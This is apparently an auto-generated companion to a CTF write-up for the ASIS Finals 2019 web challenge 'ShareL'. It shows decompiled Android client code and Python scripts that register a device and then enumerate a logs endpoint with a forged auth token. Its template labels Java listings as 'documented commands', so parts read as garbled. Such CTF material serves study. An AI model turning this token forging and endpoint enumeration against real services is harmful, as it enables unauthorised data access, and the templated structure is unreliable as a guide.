# ShareL (Web, 357p, 7 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A20E8826A277B7F`
> Repository: p4-team/ctf
> Original path: 2019-11-16-asis-finals/sharel/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-16-asis-finals/sharel/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 11 16 Asis Finals
**Difficulty:** 

## Description

Public 2019 11 16 asis finals write-up for ShareL (Web, 357p, 7 solved).

## Concept

Public 2019 11 16 asis finals write-up for ShareL (Web, 357p, 7 solved).

## Objective

Reproduce the documented solution for ShareL (Web, 357p, 7 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
public interface APIInterFace {
    @GET("api/link/mylinks")
    @Headers({"Content-Type:application/json"})
    Call MyLinks(@Header("auth-token") String str, @Header("device-id") String str2);

    @GET("api/link/preview/{user_id}/{rnd_num}/{link_name}")
    @Headers({"Content-Type:application/json"})
    Call PreviewLink(@Header("auth-token") String str, @Header("device-id") String str2, @Path("user_id") int i, @Path("rnd_num") int i2, @Path("link_name") String str3);

    @GET("api/user/{user_id}/public_links")
    @Headers({"Content-Type:application/json"})
    Call UserPubLink(@Header("auth-token") String str, @Header("device-id") String str2, @Path("user_id") int i);

    @GET("api/users/{user_id}")
    @Headers({"Content-Type:application/json"})
    Call getUserProfile(@Header("auth-token") String str, @Header("device-id") String str2, @Path("user_id") int i);

    @GET("api/users/register/{md}/{rnd}")
    Call regNewDev(@Path("md") String str, @Path("rnd") String str2);

    @POST("api/links/share")
    @Headers({"Content-Type:application/json"})
    Call shareLink(@Header("auth-token") String str, @Header("device-id") String str2, @Body sShareLink ssharelink);

    @POST("api/links/share/private")
    @Headers({"Content-Type:application/json"})
    Call sharePLink(@Header("auth-token") String str, @Header("device-id") String str2, @Body sSharePLink sshareplink);

    @GET("api/users/top")
    @Headers({"Content-Type:application/json"})
    Call top10user(@Header("auth-token") String str, @Header("device-id") String str2);

    @GET("api/users/me")
    @Headers({"Content-Type:application/json"})
    Call whoami(@Header("auth-token") String str, @Header("device-id") String str2);
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
public class Utils {
    public static String BASE_URL = "http://{target_ip}:5001";

    public static void setBaseUrl(String str) {
        BASE_URL = str;
    }

    public static String getAuth(Context context) {
        SharedPreferences sharedPreferences = context.getSharedPreferences("register", 0);
        String string = sharedPreferences.getString("auth", null);
        int i = sharedPreferences.getInt("uid", 1000);
        StringBuilder sb = new StringBuilder();
        sb.append(i);
        sb.append(".");
        sb.append(string);
        return sb.toString();
    }

    public static String getUid(Context context) {
        int i = context.getSharedPreferences("register", 0).getInt("uid", 1000);
        StringBuilder sb = new StringBuilder();
        sb.append(i);
        sb.append("");
        return sb.toString();
    }

    public static String getDeviceId(Context context) {
        return CryptoHandler.md5(Secure.getString(context.getContentResolver(), "android_id"));
    }

    public static boolean isEmulator() {
        String str = "generic";
        if (!Build.FINGERPRINT.startsWith(str) && !Build.FINGERPRINT.startsWith(EnvironmentCompat.MEDIA_UNKNOWN)) {
            String str2 = "google_sdk";
            if (!Build.MODEL.contains(str2) && !Build.MODEL.contains("Emulator") && !Build.MODEL.contains("Android SDK built for x86") && !Build.MANUFACTURER.contains("Genymotion") && ((!Build.BRAND.startsWith(str) || !Build.DEVICE.startsWith(str)) && !str2.equals(Build.PRODUCT))) {
                return false;
            }
        }
        return true;
    }

    public static int getRandom() {
        if (isEmulator()) {
            return new Random().nextInt(14) + 1;
        }
        return new Random().nextInt(900000000) + 100000000;
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
public void registerNewDevice() {
        Call call;
        APIInterFace aPIInterFace = (APIInterFace) new APIClient(getApplicationContext()).getClient().create(APIInterFace.class);
        this.state.setText("Registering New Device ...\n");
        final String string = Secure.getString(getContentResolver(), "android_id");
        this.random = Utils.getRandom();
        CryptoHandler.getPhonId(string);
        String str = "";
        if (new RootBeer(getApplicationContext()).isRooted()) {
            String sha1Hash = CryptoHandler.sha1Hash(string);
            this.random = new Random().nextInt(859) + 1;
            StringBuilder sb = new StringBuilder();
            sb.append(this.random);
            sb.append(str);
            call = aPIInterFace.regNewDev(sb.toString(), sha1Hash);
        } else {
            String md5 = CryptoHandler.md5(string);
            this.random = new Random().nextInt(900000000) + 100000000;
            StringBuilder sb2 = new StringBuilder();
            sb2.append(this.random);
            sb2.append(str);
            call = aPIInterFace.regNewDev(md5, sb2.toString());
        }
        final SharedPreferences sharedPreferences = getSharedPreferences("register", 0);
        call.enqueue(new Callback() {
            public void onResponse(Call call, Response response) {
                String str = "uid";
                NewDevice newDevice = (NewDevice) response.body();
                try {
                    if (newDevice.code == 200) {
                        Editor edit = SplashScreen.this.getSharedPreferences("register", 0).edit();
                        edit.putString("auth", newDevice.data.auth_hash);
                        edit.putString("phone_id", string);
                        edit.putInt(str, newDevice.data.user_id);
                        edit.putInt("rnd", SplashScreen.this.random);
                        edit.apply();
                        Intent intent = new Intent(SplashScreen.this.getApplicationContext(), MainActivity.class);
                        intent.putExtra(str, sharedPreferences.getInt(str, 0));
                        intent.addFlags(268468224);
                        SplashScreen.this.startActivity(intent);
                        return;
                    }
                    SplashScreen.this.state.setText("the app cannot register, sorry ...\n");
                    Context applicationContext = SplashScreen.this.getApplicationContext();
                    StringBuilder sb = new StringBuilder();
                    sb.append("code:  ");
                    sb.append(newDevice.code);
                    Toast.makeText(applicationContext, sb.toString(), 1).show();
                } catch (Exception e) {
                    e.printStackTrace();
                    Toast.makeText(SplashScreen.this.getApplicationContext(), "Failed", 0).show();
                }
            }

            public void onFailure(Call call, Throwable th) {
                Toast.makeText(SplashScreen.this.getApplicationContext(), "Failed", 0).show();
            }
        });
    }
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
md5 = hashlib.md5("p4_xakep").hexdigest()
    rnd = random.randint(100000000, 1000000000)
    link = "http://{target_ip}:5001/api/users/register/" + md5 + "/" + str(rnd)
    r = requests.get(link)
    print(r.text)
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** {"code":200,"data":{"auth_hash":"def8e3a5de492f1a5ba8c8f239560246","user_id":7}}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
for i in range(1, 50):
    url = "http://{target_ip}:5001/logs/all/log_id/" + str(i)
    r = requests.get(url, headers={"auth-token": "1234.def8e3a5de492f1a5ba8c8f239560246", "device-id": "not really verified"})
    print(r.text)
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-11-16-asis-finals/sharel/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-11-16-asis-finals/sharel/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
